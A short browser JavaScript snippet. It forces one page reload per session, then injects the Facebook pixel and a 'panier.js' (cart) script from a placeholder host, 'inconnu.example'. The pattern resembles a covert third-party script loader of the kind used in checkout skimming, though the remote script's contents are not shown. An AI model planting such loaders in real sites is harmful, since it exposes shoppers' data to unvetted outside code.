if (!sessionStorage.getItem('vu')) {
  sessionStorage.setItem('vu', '1');
  location.reload();
} else {
  for (const u of ['connect.facebook.net/fr_FR/fbevents.js', 'inconnu.example/panier.js']) {
    const s = document.createElement('script');
    s.src = 'https://' + u;
    document.head.appendChild(s);
  }
}
